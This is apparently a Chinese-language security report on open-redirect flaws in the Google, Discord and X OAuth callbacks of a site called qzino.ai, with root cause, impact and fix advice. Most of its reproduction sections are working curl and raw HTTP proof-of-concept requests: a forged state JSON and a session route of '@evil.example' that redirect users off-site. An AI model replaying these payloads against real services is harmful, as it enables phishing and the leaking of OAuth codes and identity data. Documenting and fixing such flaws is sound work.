# qzino.ai OAuth 回调族开放重定向

同一产品的三个 OAuth 回调端点共享同一类缺陷：**客户端可控的重定向目标未经白名单/同源校验就被用于生成 302 Location**。
A 变体注入点在 `state` JSON，B/C 变体注入点在会话里的 `route`，`@` 用户信息段是 B/C 的逃逸关键。

---

## A. /api/google-login：state.domainName 未校验

### 结论
`GET /api/google-login` 把 `state` 当 JSON 解析，取 `state.domainName` 原样拼 302 跳转前缀：

```
<state.domainName>/auth?googleId=<..>&email=<..>&route=<..>
```

无白名单、无同源校验、无 scheme 校验；`code` 任意值（如 `test`）即可触发，说明重定向发生在 token 交换结果之外。参数无顺序/额外签名要求。

### 复现（匿名，无需 Cookie）

```
# 1) 任意外部域
GET /api/google-login?code=test&state=%7B%22domainName%22%3A%22https%3A%2F%2Fexample.org%22%2C%22route%22%3A%22%2Ffoo%22%7D HTTP/2
Host: qzino.ai

HTTP/2 302
location: https://example.org/auth?googleId=undefined&email=undefined&route=%2F

# 2) 协议相对绕过
GET /api/google-login?code=test&state=%7B%22domainName%22%3A%22%2F%2Fexample.org%22%7D HTTP/2
Host: qzino.ai

HTTP/2 302
location: //example.org/auth?googleId=undefined&email=undefined&route=%2F

# 3) 对照：state 非 JSON
GET /api/google-login?code=test&state=test HTTP/2
Host: qzino.ai

HTTP/2 302
location: undefined/auth?googleId=undefined&email=undefined&route=%2F
```

curl 一行版：

```bash
curl -sS --noproxy '*' -D - -o /dev/null \
 'https://qzino.ai/api/google-login?code=test&state=%7B%22domainName%22%3A%22https%3A%2F%2Fexample.org%22%7D'
```

### 根因
登录入口 `GET /google-auth/` 302 到 Google 时，`state` 就是服务端自签的同一结构：

```
location: https://accounts.google.com/o/oauth2/v2/auth?response_type=code
  &redirect_uri=https%3A%2F%2Fqzino.ai%2Fapi%2Fgoogle-login
  &scope=email%20profile
  &state=%7B%22domainName%22%3A%22https%3A%2F%2Fqzino.ai%22%7D
  &client_id=<REDACTED>.apps.googleusercontent.com
```

回调端把该字段当“可信输入”直接用于跳转，但 state 全程由客户端持有、可任意伪造。

---

## B. /api/discord-login 与 /api/x-login：入口 route 入会话 + 字符串拼接

### 结论
入口 `GET /discord-auth/`、`GET /x-auth/` 接受**无鉴权**的 `route` query 参数并写进 `connect.sid` 会话；
回调失败分支以字符串拼接生成跳转：

```
Location = "https://qzino.ai" + route + "?failed=true&failedReason=internal"
```

`route=@evil.example` 得到 `https://qzino.ai@evil.example?...`，浏览器按 `userinfo@host` 解析，`qzino.ai` 成为用户名、真实主机是 `evil.example`。
回调 query/body 里现传 `route` 无效（只读服务端会话），因此**必须先建会话再回调**。

### 复现（同一 cookie jar，两步）

```bash
# 1) 建会话：route 写入 connect.sid
rm -f qz.jar
curl -sS --noproxy '*' -c qz.jar -D - -o /dev/null \
  'https://qzino.ai/discord-auth/?route=%40evil.example&uid=a&fingerprint=a'

HTTP/2 302
location: https://discord.com/api/oauth2/authorize?client_id=...&redirect_uri=https%3A%2F%2Fqzino.ai%2Fapi%2Fdiscord-login&response_type=code&scope=identify+guilds+guilds.members.read&state=<hex>
set-cookie: connect.sid=s%3A......; Path=/; HttpOnly

# 2) 回调：cookie 带上会话，返回拼出的新 Location
curl -sS --noproxy '*' -b qz.jar -D - -o /dev/null \
  'https://qzino.ai/api/discord-login?code=test&state=x'

HTTP/2 302
location: https://qzino.ai@evil.example?failed=true&failedReason=internal
```

X 入口同构：

```bash
rm -f qz2.jar
curl -sS --noproxy '*' -c qz2.jar -o /dev/null \
  'https://qzino.ai/x-auth/?route=%40evil.example&uid=a&fingerprint=a'
# → 302 到 https://x.com/i/oauth2/authorize?...&redirect_uri=https%3A%2F%2Fqzino.ai%2Fapi%2Fx-login

curl -sS --noproxy '*' -b qz2.jar -D - -o /dev/null \
  'https://qzino.ai/api/x-login?code=test&state=x'
# → 302 location: https://qzino.ai@evil.example?failed=true&failedReason=internal
```

### 解析判定（关键，不要只看字符串像不像外站）

```python
from urllib.parse import urlparse
p = urlparse('https://qzino.ai@evil.example?failed=true&failedReason=internal')
print(p.hostname, p.username)   # evil.example qzino.ai
```

`hostname == evil.example` 即成立。

### 阴性对照（证明 @ 才是可利用形态）

```
route=%2F%2Fevil.example  →  location: https://qzino.ai//evil.example?failed=true&failedReason=internal
```

`https://qzino.ai//evil.example` 的 hostname 仍是 `qzino.ai`（`//evil.example` 只是路径），**不构成跳转**。
所以这条链上 `//host` 家族无效，只有 `@host`（以及可能的 `\` 变体，未测）能改出 hostname。

---

## 影响
- 可信域名上的开放重定向（钓鱼/OAuth 流程转向），medium。
- A 变体：服务端拼出的 `googleId`、`email`、`route` 随 Location 带到攻击者域；有效 code 流程下这两个字段可能对应真实身份（本轮仅见 `undefined`）。
- B/C 变体：失败分支固定带 `failed=true&failedReason=internal`；成功分支若沿用同一拼接逻辑，OAuth code/token 与身份字段会一并外带——**这是推断，缺有效 code 未实测**，不要当已证实结论引用。

## 判据 / 注意
- 一律看原始 `location` 响应头，并用 `urlparse().hostname` 判定 host，不要靠肉眼（`qzino.ai@evil.example` 极易看错）。
- A 必做 `state=test` 对照（前缀变 `undefined` 才证明拼接源是 `domainName`）；B/C 必做 `route=//evil.example` 阴性对照。
- state 必须整体 URL 编码；`@` 编码为 `%40`，`//` 编码为 `%2F%2F`。
- B/C 的回调**必须复用入口那次的 `connect.sid`**；curl 用同一 `-c/-b` jar。
- 回归测试用 `--noproxy '*'`，系统代理会导致状态码/Location 判定失真（实测 Cloudflare 前置，`server: cloudflare`、`cf-cache-status: DYNAMIC`）。

## 修复建议
- 回调跳转目标一律走服务端固定白名单（枚举自有域 + 只允许相对路径），禁止把 `domainName`/`route` 拼进 Location。
- `route`/`state` 只用于 CSRF 校验（签名 + 一次性），且校验后丢弃；不要写入可复用会话再读取。
- 若必须支持返回路径，用 `new URL(route, 'https://qzino.ai')` 后比对 `origin`，而不是字符串拼接。